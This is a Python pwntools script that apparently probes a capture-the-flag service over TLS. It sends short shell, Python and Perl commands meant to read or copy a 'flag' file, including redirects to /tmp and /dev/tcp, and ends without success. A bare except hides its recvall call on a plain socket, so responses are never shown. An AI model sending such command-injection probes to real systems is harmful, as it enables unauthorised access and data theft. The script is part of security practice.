#!/usr/bin/env python3
from pwn import *
import ssl
import socket

context.log_level = 'warn'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

print("="*60)
print("Checking TLS certificate for hidden data")
print("="*60)

context_ssl = ssl.create_default_context()
context_ssl.check_hostname = False
context_ssl.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect((HOST, PORT))

ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)

# Get certificate
try:
    cert = ssl_sock.getpeercert()
    if cert:
        print(f"Certificate: {cert}")
        cert_str = str(cert)
        if 'flag' in cert_str.lower() or 'ctf' in cert_str.lower():
            print("[!!!] Flag might be in certificate!")
            print(cert_str)
except Exception as e:
    print(f"Could not get cert: {e}")

# Check cipher and other TLS info
print(f"Cipher: {ssl_sock.cipher()}")
print(f"Version: {ssl_sock.version()}")

ssl_sock.close()

print("\n" + "="*60)
print("Trying to write flag to accessible location")
print("="*60)

def try_write_flag(cmd, desc):
    print(f"\n[*] {desc}: {repr(cmd)}")
    
    context_ssl = ssl.create_default_context()
    context_ssl.check_hostname = False
    context_ssl.verify_mode = ssl.CERT_NONE
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(2)
    sock.connect((HOST, PORT))
    
    ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)
    ssl_sock.recv(4096)  # Skip welcome
    ssl_sock.send(cmd)
    
    try:
        response = ssl_sock.recvall(timeout=2)
        print(f"    Response: {response[:100]}")
    except:
        pass
    
    ssl_sock.close()

# Try to write flag somewhere we might read it
write_attempts = [
    (b"cat flag>/tmp/x\n", "Write to /tmp/x"),
    (b"cat flag>/dev/tcp\n", "Write to tcp - probably won't work"),
    (b"cp flag /tmp/f\n", "Copy to /tmp"),
]

for cmd, desc in write_attempts:
    if len(cmd) <= 21:
        try_write_flag(cmd, desc)

print("\n" + "="*60)
print("Maybe command is being interpreted differently?")
print("="*60)

# What if it's not bash/sh but something else executing?
# Try Python code
python_codes = [
    b"__import__('os')\n",     # Import os (18 bytes)
    b"open('flag').read\n",    # Read flag (19 bytes)
    b"print(open('f'))\n",     # Print flag file - too long
]

for code in python_codes:
    if len(code) <= 21:
        print(f"\nTrying Python: {code}")
        try_write_flag(code, "Python code")

print("\n" + "="*60)
print("Last resort: Maybe it's Perl, Ruby, or other language?")
print("="*60)

# Perl one-liners
perl = [
    b"perl -ne print\n",       # Too long
    b"open F,flag\n",          # Perl open (13 bytes)
]

for p in perl:
    if len(p) <= 21:
        print(f"\nTrying Perl: {p}")
        try_write_flag(p, "Perl code")

print("\n" + "="*60)
print("Checking if maybe output goes to stderr which gets logged")
print("="*60)

stderr_tests = [
    b"cat flag >&2\n",
    b"cat flag 2>&0\n",
    b"ls >&2\n",
]

for cmd in stderr_tests:
    try_write_flag(cmd, "Stderr redirect")

print("\n" + "="*60)
print("FINAL: Maybe the service itself has a bug in how it reads input?")
print("="*60)

# Send exactly 20 bytes without newline - maybe it reads past buffer?
context_ssl = ssl.create_default_context()
context_ssl.check_hostname = False
context_ssl.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.settimeout(5)
sock.connect((HOST, PORT))

ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)
ssl_sock.recv(4096)

print("Sending exactly 20 bytes, no newline, then waiting...")
ssl_sock.send(b"A" * 20)

import time
time.sleep(3)

print("Now sending newline separately...")
ssl_sock.send(b"\n")

try:
    all_resp = b""
    while True:
        r = ssl_sock.recv(4096)
        if not r:
            break
        all_resp += r
        print(f"Received: {r}")
except:
    pass

ssl_sock.close()

print("\n[Summary] Unable to find working exploit path")
